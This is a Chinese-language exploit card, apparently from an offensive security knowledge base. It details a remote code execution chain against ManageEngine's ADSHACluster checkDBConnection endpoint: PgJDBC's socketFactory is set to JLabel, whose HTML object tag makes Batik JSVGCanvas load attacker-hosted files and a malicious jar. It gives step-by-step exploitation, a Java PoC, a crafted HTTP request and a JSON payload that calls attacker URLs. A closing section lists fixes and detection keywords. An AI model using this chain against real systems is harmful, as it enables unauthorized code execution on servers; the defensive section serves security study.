---
id: web-java-component-pgjdbc-socketfactory-jlabel-batik-jsvgcanvas-rce
title: PgJDBC socketFactory 接 Swing JLabel HTML 对象标签：反射实例化 JLabel 加载 Batik JSVGCanvas 远程 SVG/Jar RCE（ManageEngine 实战）
type: scenario
domain: web
path: web/java/component
technique: pgjdbc-socketfactory-jlabel-batik-jsvgcanvas-rce
aliases:
- ManageEngine JDBC RCE
- ADSHACluster checkDBConnection RCE
- socketFactory=javax.swing.JLabel
- JLabel Batik JSVGCanvas
- socketFactoryArg HTML object
- PgJDBC 无 Spring 利用链
- CVE-2022-21724 Batik 变体
tags:
- java
- jdbc
- postgresql
- pgjdbc
- socketfactory
- swing
- jlabel
- batik
- jsvgcanvas
- rce
- manageengine
cve: []
affected_versions: Batik 1.14（原文标注的漏洞版本；截图中的 1.16 为修复后版本）
severity: critical
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V739
  verified_at: '2026-11-14T07:50:33+08:00'
  notes: '已对照原文与8张截图核对：img/01 MTCALL=checkDBConnection→decodeBase64Param(CLUSTER_SETTINGS)→checkDBConnection；img/02 checkDBConnection 的 DB_PROP.url/drivername/username/password→DriverManager.getConnection；img/03 postgresql-42.2.18.jar；img/04 ObjectFactory.instantiate 的 getConstructor(String.class)/tryString 调试栈；img/05 batik-all-1.16.jar（原文称截图已是修复后、此前 1.14 为漏洞版本，卡内 affected_versions 措辞一致）；img/06 本地 JLabel+JSVGCanvas 弹计算器且抛 JLabel cannot be cast to SocketFactory；img/07 ADSHACluster 请求与弹计算器；img/08 厂商回应升级 batik jar 并校验参数。修正：CLUSTER_SETTINGS 按 img/07 实为 URL query 参数（Content-Length: 0），已把『利用步骤』与 PoC 从 body 形式改为 query 形式。dedup 首候选为自身，其余 related，无同链卡；dup-scan 无涉及本篇 pair。未复现 PoC；PgJDBC CVE-2022-21724 区间参考既有 Spring 变体卡。'
---

## 一句话结论

当目标可控 PostgreSQL JDBC URL、PgJDBC 处于 `socketFactory/socketFactoryArg` 可反射实例化任意类的受影响版本、classpath 里没有 Spring 但有 Batik 时，把 `socketFactory` 设为 `javax.swing.JLabel`、`socketFactoryArg` 设为 `<html><object classid='org.apache.batik.swing.JSVGCanvas'><param name='URI' value='http://attacker/test.txt'></object>`：PgJDBC 会用该字符串调用 `JLabel` 的 String 构造函数，JLabel 解析 HTML 并实例化 Batik `JSVGCanvas`，后者按 URI 远程加载攻击者文件并进一步加载恶意 jar，实现无需 Spring 的 JDBC RCE。ManageEngine 多款产品在其 `/servlet/ADSHACluster` 的 `checkDBConnection` 中暴露该 JDBC URL 入口，实战可弹计算器/执行命令。

## 原理

- **PgJDBC 的反射实例化原语**：驱动解析 JDBC URL 时把 `socketFactory` 与 `socketFactoryArg` 存入连接 Properties；建连时 `ConnectionFactoryImpl#openConnectionImpl → SocketFactoryFactory.getSocketFactory → ObjectFactory.instantiate(classname, info, tryString=true, stringarg)`，后者会 `Class.forName(classname).getConstructor(String.class).newInstance(socketFactoryArg)`。即攻击者可以指定**任意类**并用**一个 String** 构造它。这是 CVE-2022-21724 的根因。
- **为什么选 JLabel**：`javax.swing.JLabel(String text)` 在文本以 `<html>` 开头时会走 Swing HTML 解析器；该解析器支持 `<object classid="...">` 标签，会按 `classid` 实例化对应组件并传入 `<param>` 参数。把 `classid` 指向 `org.apache.batik.swing.JSVGCanvas`、`URI` 指向远程文本/ SVG，JLabel 构造过程中就会创建 JSVGCanvas 并触发其 URI 加载。
- **Batik 链**：`JSVGCanvas` 加载远程 SVG 后会解析其中的脚本/资源引用，配合旧版 Batik（原文产品内为 1.14）可进一步让目标加载远程恶意 jar（`application/java-archive` / `SVG-Handler-Class` 一类机制，CVE-2022-39197 的公开 PoC 即用 JLabel HTML 对象标签触发），jar 内的 `EventListenerInitializer`/`ScriptHandler` 执行代码。即使实例化结束后 PgJDBC 因 `JLabel cannot be cast to javax.net.SocketFactory` 抛 `ClassCastException`，副作用已经发生，RCE 不受影响。
- **为什么绕开现有 Spring 链**：CVE-2022-21724 的公开利用多用 `ClassPathXmlApplicationContext` 加载 Spring XML，但 ManageEngine 产品架构统一、classpath 里没有 Spring；攻击面必须换成产品自带组件。原文在 ManageEngine 多款产品中发现 `batik-all`（漏洞版本 1.14，修复后为 1.16），于是把「任意 String 构造」契约接到 JLabel + Batik 上。
- **入口与编码**：`/servlet/ADSHACluster?MTCALL=checkDBConnection` 读取 `CLUSTER_SETTINGS` 参数，先 base64 解码为 JSON（`DB_PROP.url/drivername/username/password`），再 `DriverManager.getConnection(dbUrl, user, pass)`。请求外层还需对 base64 结果再做一次 URL 编码：base64 中的 `+`、`=` 等字符经过 Tomcat 参数解析会被改写，直接发送会破坏数据（原文踩坑点）。
- **限制**：该 servlet 接口要求产品安装时自动生成的随机 `AuthKey`（示例 `AuthKey=admin` 为本地环境），因此不是未授权 RCE，而是**拿到可读取该 key 的账号后的管理员提权**；漏洞本身（JDBC URL → 任意类实例化）在其它暴露连接测试/数据源配置的入口同样成立。

## 触发条件

- 目标允许攻击者控制 PostgreSQL JDBC URL（数据源配置、连接测试接口、监控模板等），且 PgJDBC 为 CVE-2022-21724 受影响版本（示例产品内 `postgresql-42.2.18.jar`）。
- classpath 存在 Batik（示例 `batik-all` 1.14；1.16 已按厂商修复）与 Swing（JDK 自带）。
- 目标可访问攻击者 HTTP 服务以加载远程 test.txt/SVG/jar；或可用 `file:` 指向本地可控文件。
- 攻击者能通过入口的鉴权（示例需安装时生成的随机 AuthKey/管理员会话）。
- PgJDBC 建连失败不影响利用：异常发生在反射实例化之后。

## 利用步骤

1. 探测依赖：确认产品内 PgJDBC 版本在受影响区间且存在 `batik-all` 漏洞版本（原文产品目录可见 `postgresql-42.2.18.jar`、`batik-all-1.16.jar`，作者说明此前为 1.14）。
2. 在攻击机准备远程文件：`test.txt`/恶意 SVG，以及触发 `EventListenerInitializer`/脚本加载的恶意 jar；启动 HTTP 服务。
3. 构造 JDBC URL：
   `jdbc:postgresql://127.0.0.1:5432/test/?socketFactory=javax.swing.JLabel&socketFactoryArg=<html><object classid='org.apache.batik.swing.JSVGCanvas'><param name='URI' value='http://attacker:6565/test.txt'></object>`
4. 本地验证：`Class.forName("org.postgresql.Driver"); DriverManager.getConnection(url);`，观察计算器/命令执行，并在 `ObjectFactory.instantiate`、`SocketFactoryFactory.getSocketFactory` 下断点确认流入。
5. 构造接口请求体：`{"DB_PROP":{"url":"<上面的URL>","drivername":"org.postgresql.Driver","username":"","password":""}}`，base64 编码；再把整个 base64 字符串做 URL 编码。
6. 发送 `POST /servlet/ADSHACluster?MTCALL=checkDBConnection&AuthKey=<key>&CLUSTER_SETTINGS=<URL编码后的base64>`（原文截图中 CLUSTER_SETTINGS 放在 query、Content-Length: 0；servlet 的 request.getParameter 同样会读 URL-encoded body，放 body 亦可），服务端 URL 解码 → base64 解码 JSON 后进入 `checkDBConnection → DriverManager.getConnection`，触发 gadget。
7. 观察目标执行结果；若 `AuthKey` 不可得，改用其它暴露 JDBC URL 的入口（连接测试/数据源监控/报表数据源）。

## PoC

本地 Java 验证：

```java
Class.forName("org.postgresql.Driver");
String url = "jdbc:postgresql://127.0.0.1:5432/test/?" +
    "socketFactory=javax.swing.JLabel" +
    "&socketFactoryArg=<html><object classid='org.apache.batik.swing.JSVGCanvas'>" +
    "<param name='URI' value='http://127.0.0.1:6565/test.txt'></object>";
DriverManager.getConnection(url);   // JLabel 构造 -> JSVGCanvas 远程加载；随后抛 ClassCastException，但副作用已完成
```

接口请求（`CLUSTER_SETTINGS` 为「JSON → base64 → URL 编码」后的值；原文截图为 query 参数、Content-Length: 0）：

```http
POST /servlet/ADSHACluster?MTCALL=checkDBConnection&AuthKey=<安装时生成的随机key>&CLUSTER_SETTINGS=%65%79%4a%45%51%6c%39%51%55%6b%39%51%49%6a%70%37... HTTP/1.1
Host: target:8366
Content-Length: 0
```

原始 JSON：

```json
{"DB_PROP":{"url":"jdbc:postgresql://127.0.0.1:5432/test/?socketFactory=javax.swing.JLabel&socketFactoryArg=<html><object classid='org.apache.batik.swing.JSVGCanvas'><param name='URI' value='http://192.168.2.1:6565/test.txt'></object>","drivername":"org.postgresql.Driver","username":"","password":""}}
```

## 变体与关联

- **同一原语 + Spring sink**：[[web-java-component-pgjdbc-cve-2022-21724-socketfactory-spring-xml-rce]] 用 `ClassPathXmlApplicationContext` 加载 Spring XML，适用于 classpath 有 Spring 的目标；本卡是同类产品无 Spring 时改用 JLabel + Batik 的变体，触发条件与 PoC 明显不同。
- **Batik JSVGCanvas 的其它触发器**：[[web-java-deserialization-jndi-batik-jsvgcanvas-beanfactory-svg-jar]] 经 JNDI + Tomcat BeanFactory 调 `setURI`；本卡经「任意 String 构造函数」在 JLabel HTML 解析中创建 JSVGCanvas，属于不同入口。
- **JLabel HTML 对象标签的其它利用**：[[pentest-c2-cobaltstrike-cve-2022-39197-client-rce-counter]]（Swing 富文本渲染注入，反制 CS 客户端）；同一 JLabel+Batik 机制被移植到 JDBC 入口即本卡。
- **socketFactory 参数走私**：[[web-java-component-jdbc-duplicate-param-socketfactory-property-smuggling]]、[[web-java-component-weaver-ecology-jdbc-socketfactory-memshell]]；其它驱动（Kingbase8 等）若有同类参数亦可套用。
- **边界**：PgJDBC 已升级到修复版本、`socketFactory` 被白名单限制、classpath 无 Batik 或 Batik 已修复、目标不能出网且无法写本地文件时失效；未授权场景要求入口不鉴权，本例受随机 AuthKey 限制。

## 检测与防御

- **修复**：升级 PgJDBC 到修复版本（CVE-2022-21724 对应 42.2.25+/42.3.3+ 等）；升级 Batik 到 1.16+（厂商回应即为升级 batik jar 并校验输入参数）；禁止用户控制 JDBC URL。
- **白名单**：对 `socketFactory`/`socketFactoryArg` 只允许已知 socket 实现类，拒绝 `javax.swing.*`、`org.springframework.*`、`org.apache.batik.*` 等非预期类；JDBC URL 解析层对属性做严格校验。
- **网络与进程**：限制应用出网；监控 `ObjectFactory.instantiate`/`SocketFactoryFactory.getSocketFactory` 加载异常类；对 Java 进程加载远程 jar 与 `EventListenerInitializer` 行为告警。
- **检测**：请求中出现 `socketFactory=`、`ClassPathXmlApplicationContext`、`javax.swing.JLabel`、`batik`、`JSVGCanvas`；`CLUSTER_SETTINGS` 等 base64 参数解码后含 JDBC URL 与 HTML/object 标签；连接测试接口异常 `ClassCastException: javax.swing.JLabel cannot be cast to javax.net.SocketFactory`。
- **访问控制**：保护安装时生成的随机 AuthKey，避免低权限账号读取；连接测试/数据源配置接口应仅管理员可用并审计。
